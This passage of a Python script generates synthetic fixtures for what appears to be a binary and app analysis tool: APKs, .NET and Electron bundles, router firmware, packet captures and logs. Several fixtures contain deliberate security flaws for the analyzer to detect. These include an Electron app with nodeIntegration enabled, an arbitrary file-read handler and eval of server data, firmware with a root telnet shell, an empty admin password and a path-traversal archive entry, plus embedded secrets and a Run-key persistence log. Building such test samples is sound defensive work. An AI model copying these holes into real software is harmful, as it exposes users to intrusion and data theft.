DEX_PATH = os.path.join(ROOT, "artifacts", "classes.dex")  # opcional (lo genera gen_android.py)

def signing_block(cert_der):
    def lp(b): return struct.pack("<I", len(b)) + b
    digests = lp(lp(struct.pack("<I", 0x0103) + lp(b"\x11" * 32)))
    certs = lp(lp(cert_der))
    signed_v2 = digests + certs + lp(b"")
    signer_v2 = lp(signed_v2) + lp(lp(struct.pack("<I", 0x0103) + lp(b"\x22" * 256))) + lp(b"\x30\x82" + b"\0" * 10)
    v2 = lp(lp(signer_v2))
    signed_v3 = digests + certs + struct.pack("<II", 28, 0x7fffffff) + lp(b"")
    signer_v3 = lp(signed_v3) + struct.pack("<II", 28, 0x7fffffff) + lp(lp(struct.pack("<I", 0x0103) + lp(b"\x22" * 256))) + lp(b"\x30\x82" + b"\0" * 10)
    v3 = lp(lp(signer_v3))
    pairs = b""
    for i, v in [(0x7109871a, v2), (0xf05368c0, v3)]:
        pairs += struct.pack("<QI", len(v) + 4, i) + v
    size = len(pairs) + 8 + 16
    return struct.pack("<Q", size) + pairs + struct.pack("<Q", size) + b"APK Sig Block 42"

def apk(extra=None, signed=True):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("AndroidManifest.xml", axml(MANIFEST))
        z.writestr("resources.arsc", arsc())
        if os.path.exists(DEX_PATH):
            z.writestr("classes.dex", open(DEX_PATH, "rb").read())
        for n, d in (extra or {}).items():
            z.writestr(n, d)
        if signed:
            sf = b"Signature-Version: 1.0\r\nX-Android-APK-Signed: 2, 3\r\nCreated-By: reva\r\n\r\n"
            z.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\r\n\r\n")
            z.writestr("META-INF/CERT.SF", sf)
            z.writestr("META-INF/CERT.RSA", pkcs7(KEY, CRT, sf))
    data = b.getvalue()
    if not signed:
        return data
    eocd = data.rfind(b"PK\x05\x06")
    cd_off = struct.unpack_from("<I", data, eocd + 16)[0]
    blk = signing_block(CERT_DER)
    new = data[:cd_off] + blk + data[cd_off:eocd] + data[eocd:eocd + 16] + struct.pack("<I", cd_off + len(blk)) + data[eocd + 20:]
    return new

write("demo.apk", apk())

SNAP_HASH = b"a1b2c3d4e5f60718293a4b5c6d7e8f90"
libapp = b"\x7fELF" + b"\0" * 60 + b"_kDartVmSnapshotData\0_kDartIsolateSnapshotInstructions\0" + bytes([0xf5, 0xf5, 0xdc, 0xdc]) + struct.pack("<qq", 4096, 1) + SNAP_HASH + b"product no-code_comments no-dwarf_stack_traces_mode lazy_async_stacks arm64 android compressed-pointers null-safety\0" + b"package:revademo/main.dart\0package:http/http.dart\0package:flutter/src/widgets/framework.dart\0"
libflutter = b"\x7fELF" + b"\0" * 60 + SNAP_HASH + b"\0" + b"3.5.3 (stable) (Tue Sep 10 2024) on \"android_arm64\"\0"
write("flutter_demo.apk", apk({"lib/arm64-v8a/libapp.so": libapp, "lib/arm64-v8a/libflutter.so": libflutter, "lib/armeabi-v7a/libapp.so": libapp, "lib/armeabi-v7a/libflutter.so": libflutter}, signed=False))
write("AndroidManifest.bin.xml", axml(MANIFEST))

# ---------------------------------------------------------------- .NET: ensamblados reales (PyPI, MIT) + bundle single-file
for whl, member, name in [("clr_loader", "clr_loader/ffi/dlls/amd64/ClrLoader.dll", "ClrLoader.dll"), ("pythonnet", "pythonnet/runtime/Python.Runtime.dll", "Python.Runtime.dll")]:
    if not os.path.exists(out(name)):
        d = os.path.join(TMP, "whl")
        run(sys.executable, "-m", "pip", "download", "--no-deps", "-q", "-d", d, whl)
        w = [f for f in os.listdir(d) if f.startswith(whl.replace("-", "_"))][0]
        with zipfile.ZipFile(os.path.join(d, w)) as z:
            write(name, z.read(member))

def dotnet_bundle():
    sig = bytes([0x8b, 0x12, 0x02, 0xb9, 0x6a, 0x61, 0x20, 0x38, 0x72, 0x7b, 0x93, 0x02, 0x14, 0xd7, 0xa0, 0x32, 0x13, 0xf5, 0xb9, 0xe6, 0xef, 0xae, 0x33, 0x18, 0xee, 0x3b, 0x2d, 0xce, 0x24, 0xb3, 0x6a, 0xae])
    host = bytearray(open(out("win_imports.exe"), "rb").read())
    ph = len(host)
    host += b"\0" * 8 + sig + b"\0" * 24   # marcador del apphost (offset del manifiesto + firma)
    def s7(x):
        x = x.encode(); n = len(x); o = b""
        while True:
            c = n & 0x7f; n >>= 7
            o += bytes([c | (0x80 if n else 0)])
            if not n: return o + x
    files = [("RevaApp.dll", 1, open(out("ClrLoader.dll"), "rb").read()), ("System.Private.CoreLib.dll", 1, b"MZ" + b"\0" * 64),
             ("libSystem.Native.so", 2, b"\x7fELF" + b"\0" * 32), ("RevaApp.deps.json", 3, b'{"runtimeTarget":{"name":".NETCoreApp,Version=v8.0"}}'),
             ("RevaApp.runtimeconfig.json", 4, b'{"runtimeOptions":{"tfm":"net8.0","framework":{"name":"Microsoft.NETCore.App","version":"8.0.0"}}}')]
    entries, rc = [], (0, 0)
    for p_, t, d in files:
        entries.append((len(host), len(d), t, p_))
        if t == 4: rc = (len(host), len(d))
        if t == 3: dj = (len(host), len(d))
        host += d
    man = struct.pack("<IIi", 6, 0, len(files)) + s7("RevaBundleId") + struct.pack("<qqqqQ", dj[0], dj[1], rc[0], rc[1], 0)
    for o, n, t, p_ in entries:
        man += struct.pack("<qqq", o, n, 0) + bytes([t]) + s7(p_)
    moff = len(host)
    host += man
    struct.pack_into("<Q", host, ph, moff)
    return bytes(host)
write("dotnet_singlefile.exe", dotnet_bundle())

# ---------------------------------------------------------------- Electron: app.asar + unpacked + add-on nativo + exe con fuses
import shutil
def asar_pack(files):
    tree, data, off = {"files": {}}, b"", 0
    for path, content, unpacked in files:
        node = tree
        parts = path.split("/")
        for d in parts[:-1]:
            node = node["files"].setdefault(d, {"files": {}})
        e = {"size": len(content)}
        if unpacked:
            e["unpacked"] = True
        else:
            e["offset"] = str(off)
            e["integrity"] = {"algorithm": "SHA256", "hash": hashlib.sha256(content).hexdigest(), "blockSize": 4194304, "blocks": [hashlib.sha256(content).hexdigest()]}
            data += content
            off += len(content)
        node["files"][parts[-1]] = e
    j = json.dumps(tree, separators=(",", ":")).encode()
    jp = j + b"\0" * ((4 - len(j) % 4) % 4)
    hp = struct.pack("<II", 4 + len(jp), len(j)) + jp
    return struct.pack("<II", 4, len(hp)) + hp + data

ea = out("electron_app")
shutil.rmtree(ea, ignore_errors=True)
os.makedirs(os.path.join(ea, "resources", "app.asar.unpacked", "native"), exist_ok=True)
MAIN_JS = b"""const { app, BrowserWindow, ipcMain, shell } = require('electron');
const path = require('node:path');
const { exec } = require('child_process');
const Store = require('electron-store');
function create() {
  const win = new BrowserWindow({ webPreferences: { nodeIntegration: true, contextIsolation: false, sandbox: false, preload: path.join(__dirname, 'preload.js') } });
  win.loadFile('index.html');
  win.webContents.send('app:ready', 1);
}
ipcMain.handle('auth:login', async (e, user, pass) => fetch('https://api.reva-electron.test/v2/login', { method: 'POST' }));
ipcMain.on('shell:open', (e, url) => shell.openExternal(url));
ipcMain.handle('fs:read', (e, p) => require('fs').readFileSync(p, 'utf8'));
app.whenReady().then(create);
"""
PRELOAD = b"""const { contextBridge, ipcRenderer } = require('electron');
contextBridge.exposeInMainWorld('api', { login: (u, p) => ipcRenderer.invoke('auth:login', u, p), open: (u) => ipcRenderer.send('shell:open', u), debug: () => ipcRenderer.invoke('dev:eval') });
"""
SERVER = b"""import express from 'express';
import { readFile } from 'fs/promises';
const app = express();
app.get('/health', (req, res) => res.send('ok'));
app.post('/api/v1/upload', (req, res) => res.json({}));
router.delete('/api/v1/items/:id', del);
const ws = 'wss://socket.reva-electron.test/live';
"""
RENDERER = b"""import { format } from './util.js';
async function load() { const r = await axios.get('https://api.reva-electron.test/v2/items'); document.getElementById('x').innerHTML = r.data; eval(r.data.code); }
const m = await import('./lazy.js');
"""
BUNDLE = b"!function(){var e=require('electron');fetch('/api/config')}();\n//# sourceMappingURL=bundle.min.js.map\n"
SMAP = json.dumps({"version": 3, "file": "bundle.min.js", "sources": ["webpack:///src/index.ts", "webpack:///src/api/client.ts"], "sourcesContent": ["export const a = 1;", None], "mappings": "AAAA"}).encode()
PKG = json.dumps({"name": "reva-electron-demo", "version": "2.1.0", "main": "main.js", "dependencies": {"electron-store": "^8.1.0", "express": "^4.19.0"}, "devDependencies": {"electron": "31.2.0"}}).encode()
gcc_addon = tmp("addon.c", "int napi_register_module_v1(void *env, void *exports){ return 0; }\nint helper(int x){ return x * 2; }\n")
addon = os.path.join(ea, "resources", "app.asar.unpacked", "native", "addon.node")
run("gcc", "-shared", "-fPIC", "-O1", gcc_addon, "-o", addon)
asar = asar_pack([("package.json", PKG, False), ("main.js", MAIN_JS, False), ("preload.js", PRELOAD, False), ("src/server.mjs", SERVER, False),
                  ("src/renderer.js", RENDERER, False), ("dist/bundle.min.js", BUNDLE, False), ("dist/bundle.min.js.map", SMAP, False),
                  ("node_modules/electron-store/package.json", b'{"name":"electron-store","version":"8.1.0"}', False),
                  ("native/addon.node", open(addon, "rb").read(), True)])
open(os.path.join(ea, "resources", "app.asar"), "wb").write(asar)
exe = b"MZ" + b"\0" * 1024 + b"Chrome/126.0.6478.127 Electron/31.2.0 Safari/537.36\0" + b"dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" + bytes([1, 8]) + b"10110r00" + b"\0" * (1 << 20)
open(os.path.join(ea, "RevaDemo.exe"), "wb").write(exe)

# ---------------------------------------------------------------- firmware compuesto
import lzma, random
def firmware():
    rnd = random.Random(1234)
    img = bytearray()
    def pad(to, fill=b"\xff"):
        while len(img) < to: img.extend(fill)
    # 1) uImage con kernel gzip
    kernel = b"\x7fELF-kernel-image" + bytes(rnd.getrandbits(8) for _ in range(3000))
    kgz = gzip.compress(kernel, mtime=0)
    hdr = struct.pack(">IIIIIIIBBBB32s", 0x27051956, 0, 1700000000, len(kgz), 0x80008000, 0x80008000, zlib.crc32(kgz), 5, 2, 2, 1, b"Linux-5.10.0-reva")
    hdr = hdr[:4] + struct.pack(">I", zlib.crc32(hdr)) + hdr[8:]
    img += hdr + kgz
    pad(0x2000)
    # 2) DTB
    dtb = struct.pack(">IIIIIIIIII", 0xd00dfeed, 64, 56, 60, 40, 17, 16, 0, 4, 0) + b"\0" * 24
    img += dtb
    pad(0x3000)
    # 3) cpio newc gzip (initramfs)
    def cpio_entry(name, data, mode):
        n = name.encode() + b"\0"
        h = b"070701" + b"".join(b"%08x" % v for v in [1, mode, 0, 0, 1, 0, len(data), 0, 0, 0, 0, len(n), 0])
        e = h + n
        e += b"\0" * ((4 - len(e) % 4) % 4)
        e += data + b"\0" * ((4 - len(data) % 4) % 4)
        return e
    busybox = open(out("hello_weak.elf"), "rb").read()
    cp = b""
    cp += cpio_entry("etc", b"", 0o040755)
    cp += cpio_entry("etc/passwd", b"root:x:0:0:root:/root:/bin/sh\nadmin:x:1000:1000::/home/admin:/bin/sh\n", 0o100644)
    cp += cpio_entry("etc/shadow", b"root:$1$abcdefgh$QWERTYUIOPASDFGHJKLZX.:19000:0:99999:7:::\nadmin::19000:0:99999:7:::\n", 0o100600)
    cp += cpio_entry("etc/init.d/rcS", b"#!/bin/sh\n/usr/sbin/telnetd -l /bin/sh\n/usr/sbin/httpd -p 80\n", 0o100755)
    cp += cpio_entry("bin/busybox", busybox, 0o100755)
    cp += cpio_entry("../../escape.txt", b"no debe salir del directorio", 0o100644)
    cp += cpio_entry("TRAILER!!!", b"", 0)
    img += gzip.compress(cp, mtime=0)
    pad(0x8000)
    # 4) squashfs (cabecera + datos de alta entropía)
    sq_data = bytes(rnd.getrandbits(8) for _ in range(0x6000))
    sb = struct.pack("<IIIIIHHHHHHQQ", 0x73717368, 42, 1700000000, 131072, 1, 4, 17, 0, 1, 4, 0, 0, 0x6000)
    img += sb.ljust(96, b"\0") + sq_data[96:]
    pad(0x10000)
    # 5) xz con configuración + clave privada PEM
    img += lzma.compress(b"wifi_password=SuperSecreta123\nadmin_token=abcd\n", format=lzma.FORMAT_XZ)
    pad(0x10800)
    img += open(KEY, "rb").read()
    pad(0x12000)
    return bytes(img)
write("router_fw.bin", firmware())

# ---------------------------------------------------------------- capturas
import plistlib
def eth_ipv4(src, dst, proto, l4):
    ip = struct.pack(">BBHHHBBH4s4s", 0x45, 0, 20 + len(l4), 1, 0, 64, proto, 0, bytes(src), bytes(dst))
    return b"\x00\x11\x22\x33\x44\x55" + b"\x66\x77\x88\x99\xaa\xbb" + b"\x08\x00" + ip + l4
def udp(sp, dp, payload):
    return struct.pack(">HHHH", sp, dp, 8 + len(payload), 0) + payload
def tcp(sp, dp, payload, flags=0x18):
    return struct.pack(">HHIIBBHHH", sp, dp, 1, 1, 0x50, flags, 65535, 0, 0) + payload
def dns_q(name, qid=0x1234, resp=False, ip=None):
    q = b"".join(bytes([len(x)]) + x.encode() for x in name.split(".")) + b"\0" + struct.pack(">HH", 1, 1)
    h = struct.pack(">HHHHHH", qid, 0x8180 if resp else 0x0100, 1, 1 if resp else 0, 0, 0)
    a = (b"\xc0\x0c" + struct.pack(">HHIH", 1, 1, 60, 4) + bytes(ip)) if resp else b""
    return h + q + a
def client_hello(sni):
    ext_sni = struct.pack(">HHHBH", 0, len(sni) + 5, len(sni) + 3, 0, len(sni)) + sni.encode()
    alpn = b"\x00\x10" + struct.pack(">HH", 14, 12) + b"\x02h2\x08http/1.1"
    exts = ext_sni + alpn
    body = b"\x03\x03" + b"\x11" * 32 + b"\x00" + struct.pack(">H", 2) + b"\x13\x01" + b"\x01\x00" + struct.pack(">H", len(exts)) + exts
    hs = b"\x01" + struct.pack(">I", len(body))[1:] + body
    return b"\x16\x03\x01" + struct.pack(">H", len(hs)) + hs
C, S, D = [192, 168, 1, 10], [93, 184, 216, 34], [8, 8, 8, 8]
PKTS = [
    eth_ipv4(C, D, 17, udp(53000, 53, dns_q("api.reva.test"))),
    eth_ipv4(D, C, 17, udp(53, 53000, dns_q("api.reva.test", resp=True, ip=S))),
    eth_ipv4(C, S, 6, tcp(50000, 443, b"", 0x02)),
    eth_ipv4(C, S, 6, tcp(50000, 443, client_hello("api.reva.test"))),
    eth_ipv4(C, S, 6, tcp(50001, 80, b"GET /v1/status?id=7 HTTP/1.1\r\nHost: legacy.reva.test\r\nUser-Agent: reva\r\n\r\n")),
    eth_ipv4(S, C, 6, tcp(80, 50001, b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")),
]
pc = struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1)
for k, pk in enumerate(PKTS):
    pc += struct.pack("<IIII", 1700000000 + k, 500 * k, len(pk), len(pk)) + pk
write("traffic.pcap", pc)
def pad4(b): return b + b"\0" * ((4 - len(b) % 4) % 4)
shb_body = struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1)
ng = struct.pack("<II", 0x0A0D0D0A, 12 + len(shb_body)) + shb_body + struct.pack("<I", 12 + len(shb_body))
idb_body = struct.pack("<HHI", 1, 0, 65535) + struct.pack("<HHB", 9, 1, 6) + b"\0\0\0" + struct.pack("<HH", 0, 0)
ng += struct.pack("<II", 1, 12 + len(idb_body)) + idb_body + struct.pack("<I", 12 + len(idb_body))
for k, pk in enumerate(PKTS):
    ts = (1700000000 + k) * 1000000
    body = struct.pack("<IIIII", 0, ts >> 32, ts & 0xffffffff, len(pk), len(pk)) + pad4(pk)
    ng += struct.pack("<II", 6, 12 + len(body)) + body + struct.pack("<I", 12 + len(body))
write("traffic.pcapng", ng)

har = {"log": {"version": "1.2", "creator": {"name": "Reva tests", "version": "1"}, "pages": [], "entries": [
    {"startedDateTime": "2025-01-01T10:00:00Z", "time": 120.5, "request": {"method": "POST", "url": "https://api.reva.test/v1/login", "headers": [{"name": "Authorization", "value": "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abcdefghijklmnopqrstuv"}]}, "response": {"status": 200, "content": {"size": 512, "mimeType": "application/json"}}},
    {"startedDateTime": "2025-01-01T10:00:01Z", "time": 30, "request": {"method": "GET", "url": "https://api.reva.test/v1/users/12345?fields=name&lang=es", "headers": []}, "response": {"status": 200, "content": {"size": 128, "mimeType": "application/json"}}},
    {"startedDateTime": "2025-01-01T10:00:02Z", "time": 31, "request": {"method": "GET", "url": "https://api.reva.test/v1/users/67890", "headers": []}, "response": {"status": 404, "content": {"size": 0, "mimeType": "application/json"}}},
    {"startedDateTime": "2025-01-01T10:00:03Z", "time": 15, "request": {"method": "GET", "url": "http://cdn.reva.test/logo.png", "headers": [{"name": "Cookie", "value": "session=abcdef0123456789"}]}, "response": {"status": 200, "content": {"size": 2048, "mimeType": "image/png"}}}]}}
write("session.har", json.dumps(har, indent=1).encode())
b = io.BytesIO()
with zipfile.ZipFile(b, "w") as z:
    z.writestr("raw/01_c.txt", "POST /api/token HTTP/1.1\r\nHost: auth.reva.test\r\nAuthorization: Basic dXNlcjpwYXNz\r\n\r\nuser=a")
    z.writestr("raw/01_s.txt", "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{\"t\":1}")
    z.writestr("raw/01_m.xml", "<Session/>")
    z.writestr("raw/02_c.txt", "CONNECT secure.reva.test:443 HTTP/1.1\r\nHost: secure.reva.test:443\r\n\r\n")
    z.writestr("raw/02_s.txt", "HTTP/1.1 200 Connection Established\r\n\r\n")
write("fiddler.saz", b.getvalue())
b = io.BytesIO()
with zipfile.ZipFile(b, "w") as z:
    z.writestr("version", "2")
    z.writestr("metadata", "[global]\nsigrok version=0.5.2\n\n[device 1]\ncapturefile=logic-1\ntotal probes=2\nsamplerate=1 MHz\ntotal analog=0\nprobe1=SCL\nprobe2=SDA\nunitsize=1\n")
    z.writestr("logic-1-1", bytes([0b11, 0b10, 0b00, 0b01] * 2500))
write("i2c_capture.sr", b.getvalue())

appd = out("RevaDemo.app")
shutil.rmtree(appd, ignore_errors=True)
os.makedirs(os.path.join(appd, "Frameworks", "Alamofire.framework"), exist_ok=True)
os.makedirs(os.path.join(appd, "es.lproj"), exist_ok=True)
os.makedirs(os.path.join(appd, "PlugIns", "Widget.appex"), exist_ok=True)
info = {"CFBundleIdentifier": "com.reva.demo", "CFBundleName": "RevaDemo", "CFBundleShortVersionString": "1.4", "CFBundleVersion": "42", "CFBundleExecutable": "RevaDemo", "MinimumOSVersion": "15.0",
        "CFBundleURLTypes": [{"CFBundleURLSchemes": ["revademo", "fb123456"]}], "NSCameraUsageDescription": "Escanear códigos", "NSLocationWhenInUseUsageDescription": "Tiendas cercanas",
        "NSAppTransportSecurity": {"NSAllowsArbitraryLoads": True, "NSExceptionDomains": {"legacy.reva.test": {"NSExceptionAllowsInsecureHTTPLoads": True}}}, "UIBackgroundModes": ["location", "fetch"]}
open(os.path.join(appd, "Info.plist"), "wb").write(plistlib.dumps(info, fmt=plistlib.FMT_BINARY))
prof = {"Name": "Reva Dev Profile", "AppIDName": "RevaDemo", "TeamName": "Reva Fixtures", "TeamIdentifier": ["ABCDE12345"], "ProvisionedDevices": ["0000-1111", "2222-3333"],
        "Entitlements": {"application-identifier": "ABCDE12345.com.reva.demo", "get-task-allow": True, "aps-environment": "development"}}
open(os.path.join(appd, "embedded.mobileprovision"), "wb").write(pkcs7(KEY, CRT, plistlib.dumps(prof)))
ent = plistlib.dumps({"get-task-allow": True, "com.apple.security.application-groups": ["group.com.reva.demo"]})
exe = open(os.path.join(ROOT, "App_arm64"), "rb").read() + bytes([0xfa, 0xde, 0x71, 0x71]) + struct.pack(">I", 8 + len(ent)) + ent
open(os.path.join(appd, "RevaDemo"), "wb").write(exe)

write("trace.strace", b"""1201  10:00:00.000001 execve("/usr/bin/revaapp", ["revaapp"], 0x7ffc /* 20 vars */) = 0
1201  10:00:00.000100 openat(AT_FDCWD, "/etc/ld.so.cache", O_RDONLY|O_CLOEXEC) = 3
1201  10:00:00.000200 openat(AT_FDCWD, "/home/u/.config/reva/token", O_RDONLY) = -1 ENOENT (No such file or directory)
1201  10:00:00.000300 openat(AT_FDCWD, "/tmp/reva.log", O_WRONLY|O_CREAT|O_APPEND, 0644) = 4
1201  10:00:00.000400 socket(AF_INET, SOCK_STREAM, IPPROTO_TCP) = 5
1201  10:00:00.000500 connect(5, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("93.184.216.34")}, 16) = 0
1202  10:00:00.000600 execve("/bin/sh", ["sh", "-c", "id"], 0x55 /* 20 vars */) = 0
1201  10:00:00.000700 unlinkat(AT_FDCWD, "/tmp/reva.lock", 0) = 0
""")
write("procmon.csv", "\ufeff\"Time of Day\",\"Process Name\",\"PID\",\"Operation\",\"Path\",\"Result\",\"Detail\"\n"
      "\"10:00:00\",\"RevaDemo.exe\",\"4242\",\"RegSetValue\",\"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\RevaDemo\",\"SUCCESS\",\"Type: REG_SZ\"\n"
      "\"10:00:01\",\"RevaDemo.exe\",\"4242\",\"CreateFile\",\"C:\\Users\\u\\AppData\\Roaming\\Reva\\cfg.json\",\"SUCCESS\",\"\"\n"
      "\"10:00:02\",\"RevaDemo.exe\",\"4242\",\"TCP Connect\",\"desktop:50000 -> api.reva.test:https\",\"SUCCESS\",\"\"\n"
      "\"10:00:03\",\"RevaDemo.exe\",\"4242\",\"Process Create\",\"C:\\Windows\\System32\\cmd.exe\",\"SUCCESS\",\"\"\n".encode("utf-8"))

site = out("website")
shutil.rmtree(site, ignore_errors=True)
os.makedirs(os.path.join(site, "js"), exist_ok=True)
open(os.path.join(site, "index.html"), "w").write("""<!doctype html><html><head>
<meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self' https://cdn.reva.test">
<script src="https://cdn.reva.test/lib.js"></script>
<script src="https://cdn2.reva.test/analytics.js" integrity="sha384-abc" crossorigin="anonymous"></script>
<script src="js/app.js"></script>
<script>window.API = 'https://api.reva.test/v3'; fetch('/api/session');</script>
</head><body onload="init()">
<form action="https://login.reva.test/auth" method="post"><input type="password" name="p"><input type="hidden" name="csrf" value="x"></form>
<iframe src="https://ads.reva.test/frame"></iframe>
<a href="https://docs.reva.test/help">ayuda</a>
</body></html>""")
open(os.path.join(site, "js", "app.js"), "w").write("axios.post('https://api.reva.test/v3/orders', {}); document.body.innerHTML = location.hash;\n")

inst = out("install_demo")
shutil.rmtree(inst, ignore_errors=True)
for d in ["lib", "resources", "tools", "config"]:
    os.makedirs(os.path.join(inst, d), exist_ok=True)
shutil.copy(out("win_imports.exe"), os.path.join(inst, "RevaDemo.exe"))
shutil.copy(out("ClrLoader.dll"), os.path.join(inst, "lib", "Helper.dll"))
shutil.copy(os.path.join(ea, "resources", "app.asar"), os.path.join(inst, "resources", "app.asar"))
shutil.copy(out("pyinstaller_app.elf"), os.path.join(inst, "tools", "sync-agent"))
shutil.copy(out("go_hello.elf"), os.path.join(inst, "tools", "go-helper"))
open(os.path.join(inst, "resources", "app-update.yml"), "w").write("provider: generic\nurl: https://updates.reva.test/\n")
open(os.path.join(inst, "config", "settings.json"), "w").write('{"apiKey": "k-123", "endpoint": "https://api.reva.test"}')

print("fixtures en", OUT)
for f in sorted(os.listdir(OUT)):
    if os.path.isfile(out(f)):
        print(f"  {f:32} {os.path.getsize(out(f)):>9}")
